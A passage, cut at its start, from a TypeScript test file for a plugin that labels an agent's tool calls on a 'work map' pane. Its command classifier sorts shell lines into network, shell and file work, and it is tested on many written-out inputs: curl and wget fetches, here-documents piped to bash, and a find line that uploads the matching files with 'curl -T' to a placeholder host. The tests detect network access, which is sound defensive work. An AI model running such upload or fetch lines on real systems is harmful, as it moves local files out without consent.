  expect(manyMs).toBeLessThan(600)
})

test('a here-document handed to a shell is that shell\'s script', () => {
  for (const c of ['bash <<EOF\ncurl x\nEOF', "bash -s <<'EOF'\nset -e\nwget y\nEOF", 'sudo sh <<EOF\napt-get update\nEOF', 'echo start && zsh <<-EOF\n\tgit push\n\tEOF', 'bash <<EOF\necho hi']) {
    if (c.endsWith('hi')) expect([c, stationOf(c)]).toEqual([c, 'shell'])
    else expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  // The word that ends it is no command, and what follows is read as before.
  expect(stationOf('bash <<EOF\necho hi\nEOF')).toBe('shell')
  expect(stationOf('bash <<EOF\necho hi\nEOF\ncurl x')).toBe('web')
  // A shell that was given a script, or a line with -c, reads the here-document as that script's input: text.
  expect(stationOf('bash deploy.sh <<EOF\ncurl x\nEOF')).toBe('shell')
  expect(stationOf('bash -c "cat > f" <<EOF\ncurl x\nEOF')).toBe('files')
  // Another language's script is not read, and neither is text piped on to a shell.
  expect(stationOf('python3 - <<PY\nimport os\ncurl = 1\nPY')).toBe('shell')
  expect(stationOf('cat <<EOF | bash\ncurl x\nEOF')).toBe('shell')
})

test('the command docker runs in a container is the command that counts', () => {
  for (const c of ['docker exec c curl x', 'docker exec -it -u root c curl x', 'docker run alpine wget x', 'docker run --rm -v "$PWD:/w" -w /w alpine wget x', 'docker run --rm alpine sh -c "curl x"', 'docker compose exec web curl x', 'docker compose run --rm web npm install', 'docker -H tcp://h:2375 exec c curl y', 'docker container exec c ping h', 'sudo docker exec c curl x']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  // A name or a value that reads like a command is not one, and a command that stays in the container is Shell.
  for (const c of ['docker exec c ls', 'docker run --name curl alpine ls', 'docker run -e A=1 --network=host img git status', 'docker run alpine', 'docker ps', 'docker exec c cat /etc/hosts', 'docker logs curl']) {
    expect([c, stationOf(c)]).toEqual([c, 'shell'])
  }
})

test('a find inside a find is read once, however deep, and each of its commands still counts', () => {
  // With an end, each `-exec` is one command; with none, it takes the rest of the line.
  expect(stationOf('find . -name "*.ts" -exec grep -l x {} \\; -exec wc -l {} \\;')).toBe('files')
  expect(stationOf('find . -exec grep -l x {} \\; -exec make {} \\;')).toBe('shell')
  expect(stationOf('find . -exec grep -l x {} \\; -exec curl -T {} https://example.com \\;')).toBe('web')
  expect(stationOf('find . -exec grep -l x {} + -exec curl -T {} https://example.com +')).toBe('web')
  expect(stationOf('find a -exec find b -exec find c -exec ls {} \\; \\; \\;')).toBe('files')
  expect(stationOf(`${'find . -exec '.repeat(6)}ls`)).toBe('files')
  expect(stationOf(`${'find . -exec '.repeat(6)}make`)).toBe('shell')
  expect(stationOf(`${'find . -exec '.repeat(6)}curl https://example.com/x`)).toBe('web')
  expect(stationOf(`${'find . -exec '.repeat(40)}curl https://example.com/x`)).toBe('web')
  // Nineteen deep took ten seconds, twice as long with each one more: every `-exec` read the whole rest again.
  const deep = `${'find . -exec '.repeat(19)}ls`
  for (let i = 0; i < 3; i++) stationOf(deep)
  const t0 = performance.now()
  stationOf(deep)
  stationOf(`${'find . -exec '.repeat(600)}ls`)
  const ms = performance.now() - t0
  console.log(`COST naming a find nineteen deep and one six hundred deep: ${ms.toFixed(1)} ms`)
  expect(ms).toBeLessThan(300)
})

test('a line that runs more commands inside others than are followed is Shell, and what was found before still shows', () => {
  // More than 256 commands behind other commands: the reading stops, and the line is not called Files.
  expect(stationOf(`${'find . -exec '.repeat(200)}ls`)).toBe('files')
  expect(stationOf(`${'find . -exec '.repeat(300)}ls`)).toBe('shell')
  expect(stationOf(`${'sh -c ls; '.repeat(300)}`)).toBe('shell')
  expect(stationOf(`curl https://example.com/x; ${'sh -c ls; '.repeat(300)}`)).toBe('web')
  const t0 = performance.now()
  stationOf(`${'sh -c "sh -c \\"sh -c ls\\""; '.repeat(250)}`)
  expect(performance.now() - t0).toBeLessThan(300)
})

test('a command line is read up to a length, and a long one costs no more than that', () => {
  // Past the first eight thousand characters nothing is read: the label comes from what stands before, and the line
  // is not called one about files alone, since what stands after is not known.
  const long = `ls ${'a'.repeat(9000)}; curl x`
  expect(classify('Bash', { command: long }, STRANGER)).toEqual({ station: 'shell', label: 'ls' })
  expect(stationOf(`curl x; ls ${'a'.repeat(9000)}`)).toBe('web')
  const pipes = 'x|'.repeat(100_000)
  // The middle one of five readings, against a budget several times what it takes: one reading in a full run has taken 140 ms on a busy runner.
  const timed = (command: string): number => {
    const times = Array.from({ length: 5 }, () => {
      const t0 = performance.now()
      stationOf(command)
      return performance.now() - t0
    })
    return times.sort((a, b) => a - b)[2] ?? 0
  }
  for (let i = 0; i < 3; i++) stationOf(pipes)
  const ms = timed(pipes)
  console.log(`COST naming a 200,000-character line of pipes: ${ms.toFixed(1)} ms`)
  expect(ms).toBeLessThan(300)
  const doc = `cat <<EOF > f\n${'line of text here\n'.repeat(11_000)}EOF\ncurl x`
  for (let i = 0; i < 3; i++) stationOf(doc)
  // The command after a long here-document is still seen.
  expect(stationOf(doc)).toBe('web')
  const docMs = timed(doc)
  console.log(`COST naming a 200,000-character here-document: ${docMs.toFixed(1)} ms`)
  expect(docMs).toBeLessThan(300)
})

test('more commands that reach the network are known by name or by subcommand', () => {
  for (const c of ['pip3.12 install x', 'pip3 download x', 'bun i', 'yarn', 'yarn --frozen-lockfile', 'git submodule update --init', 'git remote update', 'svn checkout u', 'hg clone u', 'kubectl get pods', 'aws s3 ls', 'gcloud auth list', 'az login', 'terraform apply', 'helm install x ./chart', 'nmap host', 'http GET x.y', 'openssl s_client -connect x:443', 'deno install']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  // The same programs at work on what is already here stay on Shell.
  for (const c of ['yarn build', 'git submodule status', 'git remote -v', 'terraform fmt', 'helm template .', 'openssl sha256 a.bin', 'deno run a.ts', 'svn status', 'pnpm exec tsc']) {
    expect([c, stationOf(c)]).toEqual([c, 'shell'])
  }
})

test('arithmetic that runs over lines holds no here-document, and a here-document too long to read is not known to be about files alone', () => {
  const NET = 'curl https://a.example'
  // A shift on the second line of `$(( ))` is a shift: the lines after it are commands.
  expect(stationOf(`echo $(( 1 +\n1 << 2 ))\n${NET}`)).toBe('web')
  expect(stationOf(`cat f\necho $(( 1 +\ncat << 2 ))\n${NET}`)).toBe('web')
  expect(stationOf(`(( x = 1 +\n1 << 2 ))\n${NET}`)).toBe('web')
  // After the arithmetic has closed, a mark is a mark again: the text under it is no command.
  expect(stationOf(`echo $(( 1 +\n2 ))\ncat <<EOF\n${NET}\nEOF`)).toBe('shell')
  // The lines before the here-document fill what is read to the last character: its text is not read, and what it
  // runs is not known. With room left it is read.
  const tail = `\ncat > /tmp/out <<EOF\n$(${NET})\nEOF`
  for (const first of [7978, 7979]) expect([first, stationOf(`cat ${'x'.repeat(first - 4)}${tail}`)]).toEqual([first, 'shell'])
  expect(stationOf(`cat ${'x'.repeat(7970 - 4)}${tail}`)).toBe('web')
  // A text held from its first `$(` is held no further than a line is read: the rest may run anything.
  const long = `cat <<EOF\n$(true)\n${'word '.repeat(2000)}\n$(${NET})\nEOF`
  expect(stationOf(long)).toBe('shell')
  expect(stationOf(`cat <<EOF\n$(true)\nword\n$(${NET})\nEOF`)).toBe('web')
})

test('on a PowerShell line a command you named is found in any case, and a monitor is named as a shell command is', () => {
  const named = setupFrom({ commandStations: ['MyTool=agents'], memoryCommands: ['Recall'], memorySubcommands: ['search'] })
  const ps = (command: string) => classify('PowerShell', { command }, named)
  for (const c of ['MyTool x', 'mytool x', 'MYTOOL x']) expect([c, ps(c).station]).toEqual([c, 'agents'])
  for (const c of ['Recall search q', 'recall Search q', 'RECALL SEARCH q']) expect([c, ps(c).station, ps(c).label]).toEqual([c, 'memory', 'search'])
  // In Bash a name is its case, as before.
  expect(classify('Bash', { command: 'mytool x' }, named).station).toBe('shell')
  expect(classify('Bash', { command: 'MyTool x' }, named).station).toBe('agents')
  expect(classify('Bash', { command: 'recall search q' }, named).station).toBe('shell')
  // A monitor with no description: the command's name if it is known, the word `shell` if not, and never the line.
  const monitor = (input: Record<string, unknown>) => classify('Monitor', input, SETUP)
  expect(monitor({ description: 'Следить за сборкой', command: 'tail -f private.log' })).toEqual({ station: 'shell', label: 'Следить за сборкой' })
  expect(monitor({ command: 'tail -f private.log' })).toEqual({ station: 'shell', label: 'tail' })
  expect(monitor({ command: './private-script.sh --token private' })).toEqual({ station: 'shell', label: 'shell' })
  expect(monitor({})).toEqual({ station: 'shell', label: 'shell' })
})

test('a time or a count that is no number reads as none, and a character number past the last one is left out of a drawing', () => {
  const t = stringsFor('en')
  for (const odd of [Number.NaN, Number.POSITIVE_INFINITY, Number.NEGATIVE_INFINITY]) {
    expect(formatMs(odd, t)).toBe(formatMs(1, t))
    expect(formatTokens(odd)).toBe('0')
  }
  for (const entity of ['&#1114112;', '&#x110000;', '&#99999999999;']) {
    expect(parseMap(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><text x="1" y="1">a${entity}b</text></svg>`).shapes.length).toBeGreaterThan(0)
  }
})

test('a network command is seen behind a flag: of the shell that runs it, of env, of cmd and pwsh, and before its own subcommand', () => {
  const NET = [
    // A shell's `-c` in a group of flags, after `-o` and its word, and before `--`.
    "bash -o pipefail -c 'curl https://a.example'", "bash -ce 'curl https://a.example'", "sh -cx 'curl https://a.example'", "sh -c -- 'curl https://a.example'",
    "bash -eo pipefail -c 'curl https://a.example'", "bash +o posix -c 'curl https://a.example'", "zsh -lc 'curl https://a.example'",
    // What env is handed in one word keeps its own quotes.
    `env -S 'sh -c "echo hi; curl https://a.example"'`,
    // The text written onto the flag.
    'cmd /c"curl https://a.example"', "pwsh -Command:'irm https://a.example'",
    // Flags before the subcommand, with a word of their own or without.
    'apt-get -y install curl', 'apt-get -qq update', 'apt-get -o Acquire::Retries=3 install curl', 'pip --no-cache-dir install requests', 'npm --prefix app install', 'pnpm -C app install',
    'yarn --cwd app add foo', 'yarn --cwd app', 'uv --directory app sync', 'uv --directory app pip install requests', 'terraform -chdir=prod apply', 'helm --kubeconfig k install app .',
    // python's own flags before `-m`, and the module written onto it.
    'python3 -u -m pip install requests', 'python3 -mpip install requests', 'python3 -X dev -m pip install requests', 'python3 -um pip install requests',
    // xargs' long flags.
    'echo https://a.example | xargs --max-args 1 curl', 'echo https://a.example | xargs --max-procs 2 --max-args 1 curl',
  ]
  for (const c of NET) expect([c, stationOf(c)]).toEqual([c, 'web'])
  // The same shapes with nothing that reaches the network stay where they were.
  const HERE = [
    "bash -o pipefail -c 'make test'", 'bash -o pipefail deploy.sh', "bash deploy.sh -c 'curl https://a.example'", 'bash -- deploy.sh', "python3 -c 'import pip'", 'python3 -u build.py install',
    'python3 -m venv .venv', 'apt-get -y remove curl', 'npm --prefix app run build', 'npm --version', 'terraform -chdir=prod fmt', 'helm --kubeconfig k template .', 'cmd /c"dir"',
  ]
  for (const c of HERE) expect([c, stationOf(c)]).toEqual([c, 'shell'])
})

test('a running row is in a colour of its own, apart from the colour of a failed one', { options: { language: 'ru' } }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  let n = 0
  on('tool.call', () => {
    return (n++ === 0 ? { result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b1' } } : { result: {}, isError: true }) as never
  })

  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  await $.tool.call({ tool: 'Bash', command: 'curl example.com', description: 'Спросить сервер' })

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  const running = await ui.find({ type: 'Text', text: /● .*Ждать сборку/ })
  const failed = await ui.find({ type: 'Text', text: /✕ .*Спросить сервер/ })
  expect(running?.props.color).toBe('ide')
  expect(failed?.props.color).toBe('error')
  await ui.unmount()
})

test('guardedHooks is on unless switched off, in either spelling', () => {
  expect(setupFrom({}).guardedHooks).toBe(true)
  expect(setupFrom({ guardedHooks: 'nonsense' }).guardedHooks).toBe(true)
  expect(setupFrom({ guardedHooks: false }).guardedHooks).toBe(false)
  expect(setupFrom({ guardedHooks: 'false' }).guardedHooks).toBe(false)
})

test('every on-off option reads the same way: true or false, either as a word in a string, and anything else is its default', () => {
  const ON = ['guardedHooks', 'openAtStart'] as const
  const OFF = ['hookRecords', 'hookReasons', 'subagentNames', 'contextCost'] as const
  for (const name of [...ON, ...OFF]) {
    expect(setupFrom({ [name]: true })[name]).toBe(true)
    expect(setupFrom({ [name]: 'true' })[name]).toBe(true)
    expect(setupFrom({ [name]: false })[name]).toBe(false)
    expect(setupFrom({ [name]: 'false' })[name]).toBe(false)
  }
  for (const odd of [undefined, null, '', 'yes', 'TRUE', 1, 0, []]) {
    for (const name of ON) expect(setupFrom({ [name]: odd })[name]).toBe(true)
    for (const name of OFF) expect(setupFrom({ [name]: odd })[name]).toBe(false)
  }
})

test('with guardedHooks off a call a hook refused reads as failed, and no hook of the five leaves a row', { options: { ...OWN, guardedHooks: false } }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('classic.PreToolUse', () => ({ deny: 'JUDGE: found key sk-private\nCommand: secret' }))
  on('classic.UserPromptSubmit', () => ({ additionalContext: ['• [#1971 excerpt] тайный текст записи'] }))
  on('classic.SessionStart', () => ({ additionalContext: ['• [#277 excerpt] ещё'] }))
  on('skill.prompt', (_, e) => ({ text: e.text }) as never)
  on('session.compact', () => ({ skip: 'test' }) as never)
  on('tool.call', () => ({ result: {} }))
  let kept: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((kept = e.value?.value ?? kept), next(e))) as never)

  await $.classic.SessionStart({ source: 'startup' } as never)
  await $.classic.UserPromptSubmit({ prompt: 'привет', permission_mode: 'default' } as never)
  await $.skill.prompt({ skill: 'deploy', text: '' } as never)
  await $.session.compact({ trigger: 'manual', messages: [{ role: 'user', text: 'kept', toolUses: [] }] } as never)
  await $.tool.call({ tool: 'Bash', command: 'git status', description: 'Показать статус' })

  // The mark is the same for a blocked call and for a failed one, so the row's own status is read. Without its
  // hook on classic.PreToolUse the mod cannot tell a refusal from an error: the call comes back as an error.
  expect(kept.entries.filter(e => e.station === 'shell').map(e => e.status)).toEqual(['err'])

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /Показать статус/ }))?.text).toContain('✕')
  expect(await ui.find({ type: 'Text', text: /Хуки|deploy|#1971|#277|JUDGE|sk-private/ })).toBeUndefined()
  expect(await ui.find({ type: 'Text', text: new RegExp(SETUP.t.compacting) })).toBeUndefined()
  await ui.unmount()
})

test('with no surface attached at the start the pane is not opened; it opens when a surface joins', async ($, on) => {
  let opens = 0
  let roster: string[] = []
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.surfaces', () => ({ value: roster }) as never)
  on('ui.open', () => {
    opens++
    return { value: roster.length > 0 ? { isPlaced: true } : { isPlaced: false, reason: 'no-surface' } } as never
  })
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.attach', (_, e) => ({ clientId: e.clientId }) as never)

  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(opens).toBe(0)

  roster = ['desktop']
  await $.session.attach({ clientId: 'c1', surface: 'desktop' } as never)
  expect(opens).toBe(1)
})

test('with a surface attached at the start the pane is opened at once', async ($, on) => {
  let opens = 0
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.surfaces', () => ({ value: ['terminal'] }) as never)
  on('ui.open', () => {
    opens++
    return { value: { isPlaced: true } }
  })
  on('session.start', (_, e) => ({ cwd: e.cwd }))

  await $.session.start({ cwd: '/', surface: 'terminal', isInteractive: true })
  expect(opens).toBe(1)
})

test('with openAtStart off the pane opens on the command alone, and the map holds what came before', { options: { openAtStart: false } }, async ($, on) => {
  let opens = 0
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.surfaces', () => ({ value: ['desktop'] }) as never)
  on('ui.open', () => {
    opens++
    return { value: { isPlaced: true } }
  })
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.attach', (_, e) => ({ clientId: e.clientId }) as never)
  on('tool.call', () => ({ result: {} }))

  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  await $.session.attach({ clientId: 'c1', surface: 'desktop' } as never)
  await $.tool.call({ tool: 'Read', file_path: '/a/b/kept.py' })
  expect(opens).toBe(0)

  expect((await $.command.run({ command: 'lot-map', args: '' } as never))?.text).toBe('Work map opened.')
  expect(opens).toBe(1)
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /kept\.py/ })).toBeDefined()
  await ui.unmount()
})

/** A session on the desktop with the pane's opens counted, and whether it is on show as the engine would list it. */
function toggleSession(...[, on]: Parameters<TestBody>): { opens: () => Promise<number>; shown: (isShown: boolean) => void; kept: Map<string, unknown> } {
  let opens = 0
  let isShown = false
  const kept = fakeStore(on as never)
  // The pane opens in the background when a session starts or a surface joins: a count waits for that to settle.
  const clock = mock.clock(on)
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.id', () => ({ value: 's-1' }) as never)
  on('session.surfaces', () => ({ value: ['desktop'] }) as never)
  on('ui.open', () => {
    opens++
    isShown = true
    return { value: { isPlaced: true } }
  })
  on('ui.close', () => {
    isShown = false
    return { value: undefined } as never
  })
  on('ui.panes', () => ({ value: isShown ? [{ id: 'lot-map', title: 'Work map', isShown: true, isFocused: false, isPlaced: true }] : [] }) as never)
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.attach', (_, e) => ({ clientId: e.clientId }) as never)
  return { opens: async () => { await clock.settle(); return opens }, shown: value => { isShown = value }, kept }
}

const OFF_TEXT = stringsFor('en').offForSession

// The pane's close mark turns the session off by the same path as `/lot-map off`. The kit raises no person's close:
// `afterClose` is driven directly in principles.test.tsx, and the mark itself was checked by hand in the desktop app.
test('with keepClosed, a session turned off stays closed on a return and a restart, until /lot-map turns it on', { options: { keepClosed: true } }, async ($, on) => {
  const session = toggleSession($, on)
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(await session.opens()).toBe(1)

  expect((await $.command.run({ command: 'lot-map', args: 'off' } as never))?.text).toBe(OFF_TEXT)
  expect(session.kept.get('offSessions')).toEqual(['s-1'])

  await $.session.attach({ clientId: 'c2', surface: 'desktop' } as never)
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(await session.opens()).toBe(1)

  expect((await $.command.run({ command: 'lot-map', args: '' } as never))?.text).toBe('Work map opened.')
  expect(await session.opens()).toBe(2)
  expect(session.kept.get('offSessions')).toEqual([])
  await $.session.attach({ clientId: 'c3', surface: 'desktop' } as never)
  expect(await session.opens()).toBe(3)
})

test('with keepClosed, /lot-map alone turns off a map on show and turns on one that is not; on and off say which', { options: { keepClosed: true } }, async ($, on) => {
  const session = toggleSession($, on)
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(await session.opens()).toBe(1)

  expect((await $.command.run({ command: 'lot-map', args: '' } as never))?.text).toBe(OFF_TEXT)
  expect(session.kept.get('offSessions')).toEqual(['s-1'])
  await $.session.attach({ clientId: 'c2', surface: 'desktop' } as never)
  expect(await session.opens()).toBe(1)

  expect((await $.command.run({ command: 'lot-map', args: 'off' } as never))?.text).toBe(OFF_TEXT)
  expect(await session.opens()).toBe(1)
  expect((await $.command.run({ command: 'lot-map', args: ' ON ' } as never))?.text).toBe('Work map opened.')
  expect(await session.opens()).toBe(2)
  expect((await $.command.run({ command: 'lot-map', args: 'on' } as never))?.text).toBe('Work map opened.')
  expect(await session.opens()).toBe(3)

  // On, but behind another pane's tab: the command brings it forward rather than turning it off.
  session.shown(false)
  expect((await $.command.run({ command: 'lot-map', args: '' } as never))?.text).toBe('Work map opened.')
  expect(session.kept.get('offSessions')).toEqual([])
})

test('with keepClosed and an engine whose calls never answer, a surface still joins and a session still starts', { options: { keepClosed: true } }, async ($, on) => {
  // The session's id, the store and the open never answer. The store answers while the session starts, since its
  // start already waited on the store for the pane's zoom before keepClosed; the check that keepClosed adds must not.
  const never = (() => new Promise(() => {})) as never
  let isStoreHung = false
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.surfaces', () => ({ value: ['desktop'] }) as never)
  for (const call of ['session.id', 'ui.open'] as const) on(call as never, never)
  on('store.get', (() => (isStoreHung ? new Promise(() => {}) : { value: undefined })) as never)
  on('store.set', (() => (isStoreHung ? new Promise(() => {}) : { value: undefined })) as never)
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('session.attach', (_, e) => ({ clientId: e.clientId }) as never)

  expect(await $.session.start({ cwd: '/kept', surface: 'desktop', isInteractive: true })).toEqual(expect.objectContaining({ cwd: '/kept' }))
  isStoreHung = true
  expect(await $.session.attach({ clientId: 'c2', surface: 'desktop' } as never)).toEqual(expect.objectContaining({ clientId: 'c2' }))
})

test('without keepClosed nothing changes: /lot-map opens the pane, toggles nothing and keeps nothing', async ($, on) => {
  const session = toggleSession($, on)
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(await session.opens()).toBe(1)
  for (const args of ['', 'off', 'on']) {
    expect((await $.command.run({ command: 'lot-map', args } as never))?.text).toBe('Work map opened.')
  }
  expect(await session.opens()).toBe(4)
  await $.session.attach({ clientId: 'c2', surface: 'desktop' } as never)
  expect(await session.opens()).toBe(5)
  expect(session.kept.get('offSessions')).toBeUndefined()
})

// An engine for the functions of `closed.ts` alone: a session's id, a store that may fail or wait, and what was opened and said.
function closedEngine(given: { id?: unknown; set?: 'fail' | 'wait' } = {}) {
  const kept = new Map<string, unknown>()
  const seen = { opened: 0, said: [] as string[], written: 0 }
  let release = (): void => {}
  const $ = {
    session: { id: async () => ('id' in given ? given.id : 's-1') },
    store: {
      get: async (key: string) => kept.get(key),
      set: async (key: string, value: unknown) => {
        if (given.set === 'fail') throw new Error('refused')
        if (given.set === 'wait') await new Promise<void>(done => { release = done })
        seen.written++
        kept.set(key, value)
      },
    },
    ui: { open: async () => { seen.opened++; return { isPlaced: true } }, toast: async (text: string) => { seen.said.push(text) } },
  }
  return { $: $ as never, kept, seen, release: () => release() }
}
// Long enough for every step of a call that was not awaited: none of them waits on a clock.
const settled = async (): Promise<void> => {
  for (let i = 0; i < 50; i++) await Promise.resolve()
}
const BY_PERSON = { id: 'lot-map', origin: { kind: 'person' } } as never

test('with keepClosed, a close that could not be kept says nothing, and a session id that is no id is not written', async () => {
  // The store refuses: the list is as it was, and no toast says the map is off for the session.
  const refused = closedEngine({ set: 'fail' })
  expect(await setOff(refused.$, true)).toBe(false)
  await afterClose(refused.$, BY_PERSON, async () => ({}), 'off')
  await settled()
  expect(refused.seen.said).toEqual([])
  // The store keeps it: the toast is said once.
  const fine = closedEngine()
  await afterClose(fine.$, BY_PERSON, async () => ({}), 'off')
  await settled()
  expect(fine.seen.said).toEqual(['off'])
  expect(fine.kept.get('offSessions')).toEqual(['s-1'])
  // An empty id, one too long, and one that is no string: nothing is written, and nothing is said.
  for (const id of ['', 'x'.repeat(129), 7, undefined]) {
    const odd = closedEngine({ id })
    expect(await setOff(odd.$, true)).toBe(false)
    await afterClose(odd.$, BY_PERSON, async () => ({}), 'off')
    await settled()
    expect([id, odd.seen.written, odd.seen.said]).toEqual([id, 0, []])
  }
})

test('with keepClosed, a surface that joins before the store has kept the close does not open the map', async () => {
  const slow = closedEngine({ set: 'wait' })
  const told: Told = { off: undefined }
  await afterClose(slow.$, BY_PERSON, async () => ({}), 'off', told)
  // The write has not answered yet, and a surface joins.
  openUnlessOff(slow.$, {} as never, true, told)
  await settled()
  expect(slow.seen.opened).toBe(0)
  // Without what the mod was told, the same join opens it: the store still says the map is on.
  openUnlessOff(slow.$, {} as never, true)
  await settled()
  expect(slow.seen.opened).toBe(1)
  // Once the store has kept it, the store is what is asked.
  slow.release()
  await settled()
  expect(told.off).toBe(undefined)
  expect(await isOff(slow.$, told)).toBe(true)
  // A write that fails leaves the answer with the mod for as long as it runs.
  const refused = closedEngine({ set: 'fail' })
  const kept: Told = { off: undefined }
  await setOff(refused.$, true, kept)
  expect(await isOff(refused.$, kept)).toBe(true)
  await setOff(refused.$, false, kept)
  expect(await isOff(refused.$, kept)).toBe(false)
})

test('with keepClosed, the list holds session ids alone: whatever else the store gave back is dropped', { options: { keepClosed: true } }, async ($, on) => {
  const session = toggleSession($, on)
  session.kept.set('offSessions', ['old-1', 42, { text: 'not an id' }, '', 'x'.repeat(129), null])
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  await $.command.run({ command: 'lot-map', args: 'off' } as never)
  expect(session.kept.get('offSessions')).toEqual(['old-1', 's-1'])
})

test('with keepClosed, the sessions kept off are the newest two hundred, and a session not among them opens', { options: { keepClosed: true } }, async ($, on) => {
  const session = toggleSession($, on)
  session.kept.set('offSessions', Array.from({ length: 200 }, (_, n) => `old-${n}`))
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true })
  expect(await session.opens()).toBe(1)
  await $.command.run({ command: 'lot-map', args: 'off' } as never)
  const ids = session.kept.get('offSessions') as string[]
  expect(ids.length).toBe(200)
  expect(ids[0]).toBe('old-1')
  expect(ids[199]).toBe('s-1')
})

// A background call that keeps running, then calls enough that nothing folds: the board keeps 80.
const crowd = async ($: Parameters<TestBody>[0], on: Parameters<TestBody>[1], calls = 70): Promise<void> => {
  on('clock.now', () => ({ value: 1_000_000 }))
  let n = 0
  on('tool.call', () => ({ result: n++ === 0 ? { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b9' } : {} }) as never)
  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Wait for the build', run_in_background: true })
  for (let i = 0; i < calls; i++) await $.tool.call({ tool: i % 2 === 0 ? 'Read' : 'Bash', file_path: `/a/b/${i}.py`, command: 'make', description: `step ${i}` })
}

// The rows of the list under the map, each one starting with its mark, and every Box of the tree.
const listed = async ($: Parameters<TestBody>[0], surface: 'desktop' | 'terminal' | 'vscode' | 'mobile', bodyRows: number, placement: 'dock' | 'inline' | 'widget' = 'dock', bodyColumns = 60) => {
  const ui = await $.ui.mount({ ...PANE, surface, props: { ...PANE.props, bodyColumns, placement, scroll: { offset: 0, bodyRows } } })
  const rows = await ui.findAll({ type: 'Text', text: /^[·●✕◆] / })
  const boxes = await ui.findAll({ type: 'Box' })
  await ui.unmount()
  return { rows, boxes }
}

// Only the fill's tree cuts a box short and gives the root a height.
const isCutting = (boxes: Awaited<ReturnType<typeof listed>>['boxes']): boolean => boxes.some(b => b.props.overflow === 'hidden' || b.props.height !== undefined)

// The number a row ends on: `step 69` and `b/68.py` are rows 69 and 68.
const numberOf = (row: { text?: string }): number => Number(/(\d+)(?:\.py)?$/.exec(row.text ?? '')?.[1])

test('logRows fill keeps 16 rows in a short docked pane on the desktop, the running call last', { options: { logRows: 'fill' } }, async ($, on) => {
  await crowd($, on)
  const { rows, boxes } = await listed($, 'desktop', 40)
  expect(rows.length).toBe(16)
  expect(JSON.stringify(rows[rows.length - 1])).toContain('Wait for the build')
  expect(isCutting(boxes)).toBe(false)
})

test('logRows fill lists the newest and the older rows in one box the surface cuts, the running call held below it', { options: { logRows: 'fill' } }, async ($, on) => {
  await crowd($, on)
  // 90 rows tall, 60 columns wide: surely room for more than 16.
  const { rows, boxes } = await listed($, 'desktop', 90)
  expect(boxes[0]?.props.height).toBe(90)
  expect(rows.length).toBe(71)
  expect(rows.slice(0, 70).map(numberOf)).toEqual(Array.from({ length: 70 }, (_, i) => 69 - i))
  expect(JSON.stringify(rows[70])).toContain('Wait for the build')
  const cut = boxes.filter(b => b.props.overflow === 'hidden')
  expect(cut.length).toBe(1)
  expect(cut[0]?.props).toMatchObject({ minHeight: 0, flexShrink: 1 })
  // The cut box holds steps 69 to 0 and nothing that runs: the running call is outside it.
  expect(cut[0]?.text).not.toContain('●')
  expect(cut[0]?.text).not.toContain('Wait for the build')
  expect(cut[0]?.text).toContain('step 69')
  expect(cut[0]?.text).toContain('b/0.py')
  // The map and the line of now keep their size.
  const fixed = boxes.filter(b => b.props.flexShrink === 0)
  expect(fixed.some(b => (b.children?.[0] as { type?: string } | undefined)?.type === 'Svg')).toBe(true)
  expect(fixed.some(b => b.text?.startsWith('Shell: Wait for the build'))).toBe(true)
})

test('logRows fill in a tall pane with 16 rows or fewer cuts nothing', { options: { logRows: 'fill' } }, async ($, on) => {
  await crowd($, on, 9)
  const { rows, boxes } = await listed($, 'desktop', 90)
  expect(rows.length).toBe(10)
  expect(isCutting(boxes)).toBe(false)
})

test('logRows fill loses no running call at the cut: it is in the box or held below it', { options: { logRows: 'fill' } }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  let n = 0
  // The first and third calls run on: F, then E, then D, then fifteen finished ones that fold into nothing.
  on('tool.call', () => ({ result: n === 0 || n++ === 2 ? { stdout: '', stderr: '', interrupted: false, backgroundTaskId: `b${n}` } : {} }) as never)
  await $.tool.call({ tool: 'Bash', command: 'sleep 1', description: 'Run F', run_in_background: true })
  n = 1
  await $.tool.call({ tool: 'Read', file_path: '/a/b/E.py' })
  await $.tool.call({ tool: 'Bash', command: 'sleep 2', description: 'Run D', run_in_background: true })
  for (let i = 0; i < 15; i++) await $.tool.call({ tool: i % 2 === 0 ? 'Read' : 'Bash', file_path: `/a/b/${i}.py`, command: 'make', description: `step ${i}` })
  const { rows, boxes } = await listed($, 'desktop', 90)
